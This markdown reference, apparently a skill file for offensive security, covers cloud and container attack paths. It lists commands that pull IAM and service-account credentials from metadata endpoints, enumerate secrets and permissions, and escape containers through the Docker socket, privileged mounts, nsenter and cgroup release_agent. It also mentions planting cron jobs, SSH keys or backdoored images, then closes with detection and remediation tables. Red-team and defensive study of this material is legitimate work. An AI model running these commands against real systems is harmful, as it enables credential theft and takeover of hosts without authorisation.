---
name: 20-cloud-container-escape
description: Cloud and container attack paths — IAM privilege escalation, metadata abuse, Kubernetes RBAC and escape primitives, Docker socket and cgroup escapes, secrets exposure, and cross-account trust abuse across AWS, Azure, and GCP.
domain: offensive-security
keywords: [cloud, aws, azure, gcp, kubernetes, k8s, docker, container escape, iam, metadata, s3, rbac]
mitre: [T1078.004, T1552.005, T1611, T1610, T1530]
---

# Cloud & Container Escape

Cloud compromise is a permissions graph plus a metadata endpoint. Containers are
namespaces plus a shared kernel. Enumerate both, then chain.

## 1. AWS

```bash
# Credentials in the environment
aws sts get-caller-identity
aws configure list
env | grep -i aws

# Metadata (EC2)
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>

# IMDSv2
TOKEN=$(curl -sX PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 60")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/
```

Privilege escalation primitives:

- `iam:CreatePolicyVersion` + `iam:SetDefaultPolicyVersion`
- `iam:AttachUserPolicy` / `AttachRolePolicy`
- `iam:PassRole` + `lambda:CreateFunction` / `ec2:RunInstances`
- `sts:AssumeRole` chains across accounts
- `s3:GetObject` on a bucket with Terraform state
- `ssm:SendCommand` on an instance with a stronger role

```bash
# Enumerate permissions
pacu
# Or: enumerate-iam
python3 enumerate-iam.py --access-key AKIA... --secret-key ...
```

## 2. Azure

```bash
az login
az account list
az role assignment list --all --output table
az keyvault secret list --vault-name <vault>
```

Primitives: `Microsoft.ManagedIdentity/...`, `Microsoft.Authorization/roleAssignments/write`,
`Microsoft.KeyVault/vaults/secrets/read`, automation account runbooks with
contributor, and consent phishing for Graph scopes.

## 3. GCP

```bash
gcloud auth list
gcloud projects list
gcloud iam roles list --project <project>
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```

Primitives: `iam.serviceAccounts.actAs` + `compute.instances.create`,
`setIamPolicy`, `storage.objects.get`, Cloud Function deploy with a service
account, and `roles/editor` legacy grants.

## 4. Kubernetes

```bash
kubectl auth can-i --list
kubectl get secrets -A
kubectl get pods -A -o wide
kubectl get clusterrolebindings -o wide
```

Escape primitives:

| Primitive | Exploit |
|---|---|
| `privileged: true` | Mount host disk: `mount /dev/sda1 /mnt` |
| `hostPID` | `nsenter -t 1 -m -u -i -n -p` |
| `hostPath: /` | Write a cron or SSH key on the host |
| `hostNetwork` | Access node-local services and metadata |
| `CAP_SYS_ADMIN` | cgroup release_agent / core_pattern |
| `docker.sock` mounted | `docker run -v /:/host -it alpine chroot /host` |
| Service account token | `kubectl --token` with cluster-admin binding |
| Writable image | Push a backdoored tag, wait for the next pull |

## 5. Docker

```bash
id; capsh --print
ls -la /var/run/docker.sock
cat /proc/1/cgroup
mount | grep -E 'docker|overlay|host'
```

- Socket → run a privileged container mounting `/`.
- `--privileged` → `mount` the host root and `chroot`.
- `CAP_SYS_ADMIN` → `mount -t cgroup`, write `release_agent`.
- Host root via `/proc/sys/kernel/core_pattern`.

## 6. Secrets and supply chain

- Search for `.env`, Terraform state, `~/.aws`, `~/.kube/config`, CI tokens.
- GitHub Actions: `pull_request_target` + untrusted checkout, `ACTIONS_*` tokens,
  cache poisoning, and self-hosted runner persistence.
- Container registries: anonymous pull, mutable tags, missing signatures.

## 7. Detection

| Technique | Telemetry |
|---|---|
| IAM policy change | CloudTrail `CreatePolicyVersion`, `AttachRolePolicy` |
| Metadata abuse | IMDSv1 still enabled, high request volume |
| K8s exec | Audit log `pods/exec`, `create` on `pods/exec` |
| Privileged pod | Admission policy violation |
| Container escape | `mount` syscalls from container, host file access |

## 8. Remediation

- Enforce IMDSv2 and block metadata from containers.
- Remove wildcard IAM, use permission boundaries and SCPs.
- Pod Security Standards: restricted; no privileged, no hostPath, no host namespaces.
- Rotate all credentials touched, and check for persistence (new IAM users,
  Lambda layers, K8s service accounts, GitHub deploy keys).
